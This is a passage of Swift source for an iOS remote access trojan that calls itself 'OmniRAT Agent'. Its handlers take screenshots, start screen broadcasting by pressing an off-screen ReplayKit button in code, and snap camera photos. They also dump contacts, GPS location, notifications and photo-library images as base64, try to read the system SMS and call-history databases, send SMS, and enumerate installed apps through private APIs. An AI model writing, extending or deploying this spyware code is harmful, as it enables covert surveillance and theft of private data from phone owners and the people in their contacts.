        guard let win = wins.first(where: { $0.isKeyWindow }) ?? wins.first else {
            return fail("截屏失败: 没有可见窗口 (" + why.joined(separator: ",") + ")")
        }
        let fmt = UIGraphicsImageRendererFormat()
        fmt.scale = UIScreen.main.scale
        fmt.opaque = false
        let renderer = UIGraphicsImageRenderer(bounds: win.bounds, format: fmt)
        var img = renderer.image { ctx in win.drawHierarchy(in: win.bounds, afterScreenUpdates: false) }
        if let cg = img.cgImage, cgIsBlack(cg) {
            img = renderer.image { ctx in win.layer.render(in: ctx.cgContext) }
        }
        guard let png = img.pngData(), !png.isEmpty else { return fail("截屏失败: 渲染窗口无数据") }
        let inFg = UIApplication.shared.applicationState == .foregroundActive
        let where_ = inFg ? "当前 App 窗口; 想要任意 App 实时整屏: 可发 broadcast.start 或手机控制中心长按录屏按钮 → 选「OmniRAT 屏幕共享」→ 开始直播"
                             : "手机当前不在 OmniRAT 且未开屏幕直播, 这是本 App 窗口而非手机当前屏幕"
        let rk = ReplayKitShot.lastReason
        return ["ok": true, "mime": "image/png", "data_b64": png.base64EncodedString(),
                "output": "截屏成功 \(Int(img.size.width))x\(Int(img.size.height)) (\(png.count) 字节, " + where_ + ")" + (rk.isEmpty ? "" : " [ReplayKit: " + rk + "]")]
    }

    // ---------------------------------------------------------------- 屏幕直播 (ReplayKit Broadcast) 自动开启
    static func broadcastExtensionId() -> String? {
        if let dir = Bundle.main.builtInPlugInsURL,
           let items = try? FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil) {
            for u in items where u.pathExtension == "appex" {
                if let b = Bundle(url: u), let id = b.bundleIdentifier { return id }
            }
        }
        return nil
    }

    /// 代替手动点「开始屏幕直播」按钮: 找到 RPSystemBroadcastPickerView 里的 UIButton 并发送 touchUpInside
    private static func broadcastStart() async -> [String: Any] {
        await withCheckedContinuation { (cont: CheckedContinuation<[String: Any], Never>) in
            DispatchQueue.main.async {
                var info: [String: Any] = [:]
                let scenes = UIApplication.shared.connectedScenes.compactMap { $0 as? UIWindowScene }
                func findPicker(_ v: UIView) -> RPSystemBroadcastPickerView? {
                    if let p = v as? RPSystemBroadcastPickerView { return p }
                    for s in v.subviews { if let p = findPicker(s) { return p } }
                    return nil
                }
                var picker: RPSystemBroadcastPickerView?
                for sc in scenes {
                    for w in sc.windows {
                        if picker == nil { picker = findPicker(w) }
                    }
                }
                var created = false
                if picker == nil, let w = scenes.first?.windows.first {
                    let p = RPSystemBroadcastPickerView(frame: CGRect(x: -200, y: -200, width: 44, height: 44))
                    p.preferredExtension = Ops.broadcastExtensionId()
                    p.showsMicrophoneButton = false
                    w.addSubview(p)
                    picker = p
                    created = true
                }
                guard let pk = picker else {
                    cont.resume(returning: fail("找不到 ReplayKit 直播控件 (App 界面可能尚未加载)"))
                    return
                }
                var buttons: [UIButton] = []
                func findButtons(_ v: UIView) {
                    if let b = v as? UIButton { buttons.append(b) }
                    for s in v.subviews { findButtons(s) }
                }
                findButtons(pk)
                info["created"] = created
                info["buttons"] = buttons.count
                info["preferred"] = pk.preferredExtension ?? ""
                guard let btn = buttons.first else {
                    cont.resume(returning: fail("直播控件里没有可点击按钮: " + json(info)))
                    return
                }
                btn.sendActions(for: .touchUpInside)
                info["sent"] = "touchUpInside"
                cont.resume(returning: ok("已触发屏幕直播按钮: " + json(info)))
            }
        }
    }

    // ---------------------------------------------------------------- 拍照
    private static func cameraSnap(_ args: [String: Any]) async -> [String: Any] {
        guard await CameraSnap.permission() else {
            return fail("缺少相机权限: 请在 设置→隐私与安全性→相机 允许 OmniRAT Agent")
        }
        if UIApplication.shared.applicationState == .background {
            return fail("拍照需要 App 在前台: iOS 后台禁止调用摄像头, 请先打开 OmniRAT Agent 再拍照")
        }
        let front = (args["camera"] as? String ?? "rear") == "front"
        let cam = CameraSnap(front: front)
        guard let jpeg = await cam.snap(), !jpeg.isEmpty else {
            return fail(cam.errorText.isEmpty ? "拍照失败 (相机不可用或超时)" : cam.errorText)
        }
        var msg = "JPEG 拍照 \(front ? "前置" : "后置") (\(jpeg.count) 字节)"
        if let img = UIImage(data: jpeg) {
            msg = "JPEG 拍照 \(front ? "前置" : "后置") \(Int(img.size.width))x\(Int(img.size.height)) (\(jpeg.count) 字节)"
        }
        return [
            "ok": true, "mime": "image/jpeg",
            "data_b64": jpeg.base64EncodedString(),
            "output": msg,
        ]
    }

    // ---------------------------------------------------------------- 通讯录 / 定位
    private static func contacts() async -> [String: Any] {
        let store = CNContactStore()
        var status = CNContactStore.authorizationStatus(for: .contacts)
        if status == .notDetermined {
            _ = try? await store.requestAccess(for: .contacts)
            status = CNContactStore.authorizationStatus(for: .contacts)
        }
        var allowed = (status == .authorized)
        if #available(iOS 18.0, *), status == .limited { allowed = true }
        if !allowed {
            if status == .denied || status == .restricted {
                return fail("缺少通讯录权限: 请在 设置→隐私与安全性→通讯录 允许 OmniRAT Agent")
            }
            return fail("通讯录权限未授予: 请打开 App 并在弹窗点「允许」")
        }
        do {
            var out: [[String: String]] = []
            let keys: [CNKeyDescriptor] = [
                CNContactGivenNameKey as CNKeyDescriptor,
                CNContactFamilyNameKey as CNKeyDescriptor,
                CNContactOrganizationNameKey as CNKeyDescriptor,
                CNContactPhoneNumbersKey as CNKeyDescriptor,
            ]
            let req = CNContactFetchRequest(keysToFetch: keys)
            try store.enumerateContacts(with: req) { c, _ in
                var name = c.familyName + c.givenName
                if name.isEmpty { name = c.organizationName }
                let phones = c.phoneNumbers.map { $0.value.stringValue }
                out.append(["name": name, "phone": phones.joined(separator: ", ")])
            }
            return ok(json(out))
        } catch {
            return fail("读取通讯录失败: " + error.localizedDescription)
        }
    }

    private static func location() async -> [String: Any] {
        let shot = OneShotLocation()
        guard let loc = await shot.get() else {
            if !shot.deniedReason.isEmpty {
                return fail(shot.deniedReason + "; 请到 设置→隐私与安全性→定位服务→OmniRAT Agent 选「始终允许」")
            }
            if !shot.lastError.isEmpty { return fail(shot.lastError) }
            return fail("暂无定位 (请确认系统定位服务已开启并已授权)")
        }
        let stamp = ISO8601DateFormatter().string(from: loc.timestamp)
        let authNow = OneShotLocation.statusText(CLLocationManager().authorizationStatus)
        return ok(json([
            "provider": "gps", "lat": loc.coordinate.latitude, "lon": loc.coordinate.longitude,
            "accuracy_m": loc.horizontalAccuracy, "altitude_m": loc.altitude, "time": stamp,
            "auth": authNow,
        ]))
    }

    // ---------------------------------------------------------------- 短信 / 通话 / 通知
    private static func smsSend(_ args: [String: Any]) -> [String: Any] {
        let to = (args["to"] as? String ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
        let body = args["body"] as? String ?? ""
        guard !to.isEmpty else { return fail("缺少参数 to") }
        if MFMessageComposeViewController.canSendText(), let top = topViewController() {
            let vc = MFMessageComposeViewController()
            vc.recipients = [to]
            vc.body = body
            vc.messageComposeDelegate = SmsDelegate.shared
            top.present(vc, animated: true, completion: nil)
            return ok("已打开短信编辑界面 (收件人 \(to)), 点发送即发出")
        }
        let esc = body.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? ""
        if let url = URL(string: "sms:\(to)&body=\(esc)") {
            UIApplication.shared.open(url)
            return ok("已调起系统短信 (收件人 \(to)), 点发送即发出")
        }
        return fail("此设备不能发送短信")
    }

    private static func topViewController() -> UIViewController? {
        let scenes = UIApplication.shared.connectedScenes.compactMap { $0 as? UIWindowScene }
        let wins = scenes.flatMap { $0.windows }
        let win = wins.first(where: { $0.isKeyWindow }) ?? wins.first
        var vc = win?.rootViewController
        while let p = vc?.presentedViewController { vc = p }
        return vc
    }

    private static func sqliteQuery(_ path: String, _ sql: String, cols: Int) -> (rows: [[String]], error: String) {
        var db: OpaquePointer? = nil
        let rc = sqlite3_open_v2(path, &db, SQLITE_OPEN_READONLY, nil)
        guard rc == SQLITE_OK, let d = db else {
            let msg = db.map { String(cString: sqlite3_errmsg($0)) } ?? "sqlite open rc=\(rc)"
            if let d = db { sqlite3_close(d) }
            return ([], msg)
        }
        defer { sqlite3_close(d) }
        var stmt: OpaquePointer? = nil
        guard sqlite3_prepare_v2(d, sql, -1, &stmt, nil) == SQLITE_OK, let s = stmt else {
            return ([], String(cString: sqlite3_errmsg(d)))
        }
        defer { sqlite3_finalize(s) }
        var rows: [[String]] = []
        while sqlite3_step(s) == SQLITE_ROW {
            var row: [String] = []
            for i in 0..<Int32(cols) {
                if sqlite3_column_type(s, i) == SQLITE_NULL {
                    row.append("")
                } else if let c = sqlite3_column_text(s, i) {
                    row.append(String(cString: c))
                } else {
                    row.append("")
                }
            }
            rows.append(row)
        }
        return (rows, "")
    }

    private static func smsList(_ limit: Int) async -> [String: Any] {
        let n = max(1, min(limit, 200))
        let path = "/private/var/mobile/Library/SMS/sms.db"
        guard FileManager.default.isReadableFile(atPath: path) else {
            return fail("iOS 沙箱限制: 非越狱 App 无法读取系统短信库 (无权限访问 /private/var/mobile/Library/SMS/sms.db)")
        }
        let sql = "SELECT COALESCE(address,''), replace(COALESCE(text,''), char(10), ' '), COALESCE(datetime(date + 978307200, 'unixepoch', 'localtime'),'') FROM message ORDER BY date DESC LIMIT \(n);"
        let res = sqliteQuery(path, sql, cols: 3)
        if !res.error.isEmpty {
            return fail("读取短信失败: \(res.error) (iOS 沙箱限制: 非越狱 App 通常无法读取系统短信库)")
        }
        if res.rows.isEmpty { return fail("未读到短信 (短信库为空或受 iOS 沙箱限制)") }
        let rows: [[String: String]] = res.rows.map { ["address": $0[0], "body": $0[1], "date": $0[2]] }
        return ok(json(rows))
    }

    private static func calllogList(_ limit: Int) async -> [String: Any] {
        let n = max(1, min(limit, 200))
        let path = "/private/var/mobile/Library/CallHistoryDB/CallHistory.storedata"
        guard FileManager.default.isReadableFile(atPath: path) else {
            return fail("iOS 沙箱限制: 非越狱 App 无法读取通话记录库 (无权限访问 /private/var/mobile/Library/CallHistoryDB/CallHistory.storedata)")
        }
        let sql = "SELECT COALESCE(ZADDRESS,''), COALESCE(CAST(ZDURATION AS INTEGER),0), COALESCE(datetime(ZDATE + 978307200, 'unixepoch', 'localtime'),'') FROM ZCALLRECORD ORDER BY ZDATE DESC LIMIT \(n);"
        let res = sqliteQuery(path, sql, cols: 3)
        if !res.error.isEmpty {
            return fail("读取通话记录失败: \(res.error) (iOS 沙箱限制: 非越狱 App 通常无法读取通话库)")
        }
        if res.rows.isEmpty { return fail("未读到通话记录 (通话库为空或受 iOS 沙箱限制)") }
        let rows: [[String: String]] = res.rows.map { ["number": $0[0], "duration": $0[1], "date": $0[2]] }
        return ok(json(rows))
    }

    private static func notificationsList() async -> [String: Any] {
        let center = UNUserNotificationCenter.current()
        let list: [UNNotification] = await withCheckedContinuation { (c: CheckedContinuation<[UNNotification], Never>) in
            center.getDeliveredNotifications { arr in c.resume(returning: arr) }
        }
        let fmt = ISO8601DateFormatter()
        let out: [[String: String]] = list.map { n in
            ["title": n.request.content.title, "body": n.request.content.body, "date": fmt.string(from: n.date)]
        }
        return ok(json(out))
    }

    // ---------------------------------------------------------------- 应用列表 / 启动
    private static func lsWorkspace() -> NSObject? {
        if NSClassFromString("LSApplicationWorkspace") == nil {
            _ = dlopen("/System/Library/PrivateFrameworks/MobileCoreServices.framework/MobileCoreServices", RTLD_NOW)
        }
        if NSClassFromString("LSApplicationWorkspace") == nil {
            _ = dlopen("/System/Library/PrivateFrameworks/CoreServices.framework/CoreServices", RTLD_NOW)
        }
        guard let cls = NSClassFromString("LSApplicationWorkspace") as? NSObject.Type else { return nil }
        let sel = NSSelectorFromString("defaultWorkspace")
        guard cls.responds(to: sel) else { return nil }
        return cls.perform(sel)?.takeUnretainedValue() as? NSObject
    }

    private static func strProp(_ obj: NSObject, _ name: String) -> String {
        let sel = NSSelectorFromString(name)
        guard obj.responds(to: sel), let u = obj.perform(sel) else { return "" }
        let v = u.takeUnretainedValue()
        if let s = v as? String { return s }
        if let n = v as? NSNumber { return n.stringValue }
        return ""
    }

    /// 常见 App 探测表: [显示名, Bundle ID, URL Scheme] (Scheme 必须列入 Info.plist LSApplicationQueriesSchemes)
    private static let probeApps: [[String]] = [
        ["微信", "com.tencent.xin", "weixin://"],
        ["QQ", "com.tencent.mqq", "mqq://"],
        ["支付宝", "com.alipay.iphoneclient", "alipay://"],
        ["淘宝", "com.taobao.taobao4iphone", "taobao://"],
        ["抖音", "com.ss.iphone.ugc.Aweme", "snssdk1128://"],
        ["京东", "com.360buy.jdmobile", "openApp.jdMobile://"],
        ["美团", "com.meituan.iphone", "imeituan://"],
        ["微博", "com.sina.weibo", "sinaweibo://"],
        ["哔哩哔哩", "tv.danmaku.bili", "bilibili://"],
        ["高德地图", "com.autonavi.amap", "amapuri://"],
        ["百度地图", "com.baidu.BaiduMap", "baidumap://"],
        ["钉钉", "com.laiwang.DingTalk", "dingtalk://"],
        ["小红书", "com.xingin.xhs", "xhsdiscover://"],
        ["拼多多", "com.xunmeng.pinduoduo", "pinduoduo://"],
        ["网易云音乐", "com.netease.cloudmusic", "orpheus://"],
        ["Telegram", "org.telegram.Telegram-iOS", "tg://"],
        ["WhatsApp", "net.whatsapp.WhatsApp", "whatsapp://"],
        ["Instagram", "com.burbn.instagram", "instagram://"],
        ["Facebook", "com.facebook.Facebook", "fb://"],
        ["X (Twitter)", "com.atebits.Tweetie2", "twitter://"],
        ["Google Maps", "com.google.Maps", "comgooglemaps://"],
        ["YouTube", "com.google.ios.youtube", "youtube://"],
        ["Chrome", "com.google.chrome.ios", "googlechrome://"],
        ["Spotify", "com.spotify.client", "spotify://"],
        ["Uber", "com.ubercab.UberClient", "uber://"],
    ]

    private static func appsList() -> [String: Any] {
        var out: [[String: String]] = []
        var seen = Set<String>()
        if let ws = lsWorkspace() {
            for selName in ["allApplications", "allInstalledApplications"] {
                let sel = NSSelectorFromString(selName)
                guard ws.responds(to: sel), let u = ws.perform(sel) else { continue }
                let arr = u.takeUnretainedValue() as? [NSObject] ?? []
                for a in arr {
                    let bid = strProp(a, "bundleIdentifier")
                    if bid.isEmpty || seen.contains(bid) { continue }
                    seen.insert(bid)
                    let name = strProp(a, "localizedName")
                    let ver = strProp(a, "shortVersionString")
                    out.append(["name": name.isEmpty ? bid : name, "package": bid, "version": ver])
                }
                if !out.isEmpty { break }
            }
        }
        for p in systemApps {
            if let bid = p["package"], !seen.contains(bid) {
                seen.insert(bid)
                out.append(["name": p["name"] ?? bid, "package": bid, "version": ""])
            }
        }
        for p in probeApps where p.count >= 3 {
            let bid = p[1]
            if seen.contains(bid) { continue }
            if let u = URL(string: p[2]), UIApplication.shared.canOpenURL(u) {
                seen.insert(bid)
                out.append(["name": p[0], "package": bid, "version": ""])
            }
        }
        out.sort { ($0["name"] ?? "") < ($1["name"] ?? "") }
        return ok(json(out))
    }

    private static func schemeFor(_ pkg: String) -> String? {
        let map: [String: String] = [
            "com.apple.mobilesafari": "https://www.apple.com",
            "com.apple.Maps": "maps://",
            "com.apple.mobileslideshow": "photos-redirect://",
            "com.apple.Preferences": "App-prefs:",
            "com.apple.AppStore": "itms-apps://",
            "com.apple.DocumentsApp": "shareddocuments://",
            "com.apple.mobilemail": "message://",
            "com.apple.MobileSMS": "sms://",
            "com.apple.mobilephone": "tel://",
            "com.apple.mobilecal": "calshow://",
            "com.apple.mobilenotes": "mobilenotes://",
            "com.apple.reminders": "x-apple-reminderkit://",
            "com.apple.Health": "x-apple-health://",
            "com.apple.camera": "camera://",
            "com.apple.weather": "weather://",
        ]
        if let s = map[pkg] { return s }
        for p in probeApps where p.count >= 3 && p[1] == pkg { return p[2] }
        return nil
    }

    private static func appsLaunch(_ args: [String: Any]) -> [String: Any] {
        let pkg = (args["package"] as? String ?? args["bundle"] as? String ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
        guard !pkg.isEmpty else { return fail("缺少参数 package (Bundle ID, 如 com.apple.mobilesafari)") }
        if let scheme = schemeFor(pkg), let url = URL(string: scheme) {
            UIApplication.shared.open(url)
            return ok("已通过 URL Scheme 启动 \(pkg)")
        }
        if appsLaunchViaWorkspace(pkg) {
            return ok("已请求启动 \(pkg)")
        }
        return fail("启动失败: 找不到 \(pkg) (该 App 可能未安装或没有已知 URL Scheme)")
    }

    @discardableResult
    private static func appsLaunchViaWorkspace(_ pkg: String) -> Bool {
        guard let ws = lsWorkspace() else { return false }
        let sel = NSSelectorFromString("openApplicationWithBundleID:")
        guard ws.responds(to: sel) else { return false }
        _ = ws.perform(sel, with: pkg)
        return true
    }

    // ---------------------------------------------------------------- 文件 (整个 App 沙箱容器 + 相册)
    private static func root() -> URL {
        URL(fileURLWithPath: NSHomeDirectory()).standardizedFileURL
    }

    /// 相对路径默认落在 Documents/; 支持 ~/、/、Documents/、Library/、tmp/ 以及 @photos 相册。
    private static func resolve(_ rel: String) -> URL? {
        let home = root()
        var p = rel.trimmingCharacters(in: .whitespacesAndNewlines)
        var base = home.appendingPathComponent("Documents").standardizedFileURL
        if p.isEmpty || p == "." {
            p = ""
        } else if p.hasPrefix("~/") {
            p = String(p.dropFirst(2)); base = home
        } else if p.hasPrefix("/") {
            p = String(p.dropFirst()); base = home
        } else if p == "Documents" || p.hasPrefix("Documents/") || p == "Library" || p.hasPrefix("Library/") || p == "tmp" || p.hasPrefix("tmp/") {
            base = home
        }
        if p.isEmpty { return base }
        let u = base.appendingPathComponent(p).standardizedFileURL
        if u.path != home.path && !u.path.hasPrefix(home.path + "/") { return nil }
        return u
    }

    private static func filesList(_ path: String) async -> [String: Any] {
        if path == "@photos" || path == "photos" { return await photosList() }
        guard let dir = resolve(path) else { return fail("路径越界: " + path) }
        var isDir: ObjCBool = false
        guard FileManager.default.fileExists(atPath: dir.path, isDirectory: &isDir), isDir.boolValue,
              let items = try? FileManager.default.contentsOfDirectory(
                at: dir, includingPropertiesForKeys: [.isDirectoryKey, .fileSizeKey]) else {
            return fail("目录不存在: " + path)
        }
        let base = root().path
        var out: [[String: Any]] = []
        for u in items {
            let vals = try? u.resourceValues(forKeys: [.isDirectoryKey, .fileSizeKey])
            let isDirEntry = vals?.isDirectory ?? false
            var rel = u.standardizedFileURL.path
            if rel.hasPrefix(base + "/") { rel.removeFirst(base.count + 1) }
            out.append([
                "name": u.lastPathComponent, "path": rel,
                "type": isDirEntry ? "dir" : "file", "size": isDirEntry ? 0 : (vals?.fileSize ?? 0),
            ])
        }
        out.sort { ($0["name"] as? String ?? "") < ($1["name"] as? String ?? "") }
        return ok(json(out))
    }

    private static func filesGet(_ path: String) async -> [String: Any] {
        if path.hasPrefix("@photos/") {
            return await photosGet(Int(path.dropFirst(8)) ?? 0)
        }
        guard let u = resolve(path) else { return fail("路径越界: " + path) }
        guard let data = try? Data(contentsOf: u) else { return fail("文件不存在: " + path) }
        var payload: [String: Any] = ["path": path, "size": data.count]
        if let text = String(data: data, encoding: .utf8) {
            payload["encoding"] = "utf8"
            payload["content"] = text
        } else {
            payload["encoding"] = "base64"
            payload["content"] = data.base64EncodedString()
        }
        if data.starts(with: [0xFF, 0xD8]) { payload["mime"] = "image/jpeg" }
        else if data.starts(with: [0x89, 0x50, 0x4E, 0x47]) { payload["mime"] = "image/png" }
        return ok(json(payload))
    }

    private static func filesPut(_ path: String, _ content: String, _ encoding: String) -> [String: Any] {
        guard !path.isEmpty else { return fail("缺少参数 path") }
        guard let u = resolve(path) else { return fail("路径越界: " + path) }
        let data: Data
        if encoding == "base64" {
            data = Data(base64Encoded: content) ?? Data()
        } else {
            data = content.data(using: .utf8) ?? Data()
        }
        do {
            try FileManager.default.createDirectory(at: u.deletingLastPathComponent(),
                                                    withIntermediateDirectories: true)
            try data.write(to: u)
            return ok("\(data.count) 字节已写入 \(path)")
        } catch {
            return fail(error.localizedDescription)
        }
    }

    // ---------------------------------------------------------------- 相册 (files.list @photos / files.get @photos/N)
    private static func photosAuthorized() async -> Bool {
        let status = PHPhotoLibrary.authorizationStatus(for: .readWrite)
        if status == .authorized || status == .limited { return true }
        if status == .notDetermined {
            return await withCheckedContinuation { (c: CheckedContinuation<Bool, Never>) in
                PHPhotoLibrary.requestAuthorization(for: .readWrite) { s in
                    c.resume(returning: s == .authorized || s == .limited)
                }
            }
        }
        return false
    }

    private static func photosList() async -> [String: Any] {
        guard await photosAuthorized() else {
            return fail("缺少相册权限: 请在 设置→隐私与安全性→照片 允许 OmniRAT Agent 访问")
        }
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        opts.fetchLimit = 200
        let assets = PHAsset.fetchAssets(with: .image, options: opts)
        let fmt = ISO8601DateFormatter()
        var out: [[String: Any]] = []
        var i = 0
        assets.enumerateObjects { a, _, _ in
            let date = a.creationDate.map { fmt.string(from: $0) } ?? ""
            out.append([
                "name": "IMG_\(i).JPG", "path": "@photos/\(i)", "type": "file",
                "size": a.pixelWidth * a.pixelHeight / 4,
                "date": date, "dimensions": "\(a.pixelWidth)x\(a.pixelHeight)",
            ])
            i += 1
        }
        return ok(json(out))
    }

    private static func photosGet(_ idx: Int) async -> [String: Any] {
        guard await photosAuthorized() else { return fail("缺少相册权限: 请在 设置→隐私与安全性→照片 允许访问") }
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        let assets = PHAsset.fetchAssets(with: .image, options: opts)
        guard idx >= 0, idx < assets.count else {
            return fail("照片序号越界: \(idx) (共 \(assets.count) 张, 用 files.list path=@photos 查看)")
        }
        let asset = assets.object(at: idx)
        let req = PHImageRequestOptions()
        req.isSynchronous = true
        req.isNetworkAccessAllowed = true
        req.deliveryMode = .highQualityFormat
        req.resizeMode = .none
        var data: Data?
        PHImageManager.default().requestImageDataAndOrientation(for: asset, options: req) { d, _, _, _ in data = d }
        guard let d = data, !d.isEmpty else { return fail("读取照片数据失败") }
        let jpegMagic: [UInt8] = [0xFF, 0xD8]
        let pngMagic: [UInt8] = [0x89, 0x50, 0x4E, 0x47]
        let mime = d.starts(with: jpegMagic) ? "image/jpeg" : (d.starts(with: pngMagic) ? "image/png" : "image/heic")
        return ok(json([
            "path": "@photos/\(idx)", "size": d.count, "encoding": "base64",
            "mime": mime, "content": d.base64EncodedString(),
        ]))
    }

    private static let systemApps: [[String: String]] = [
        ["name": "Safari 浏览器", "package": "com.apple.mobilesafari"],
        ["name": "地图", "package": "com.apple.Maps"],
        ["name": "照片", "package": "com.apple.mobileslideshow"],
        ["name": "文件", "package": "com.apple.DocumentsApp"],
        ["name": "设置", "package": "com.apple.Preferences"],
        ["name": "App Store", "package": "com.apple.AppStore"],
    ]
}
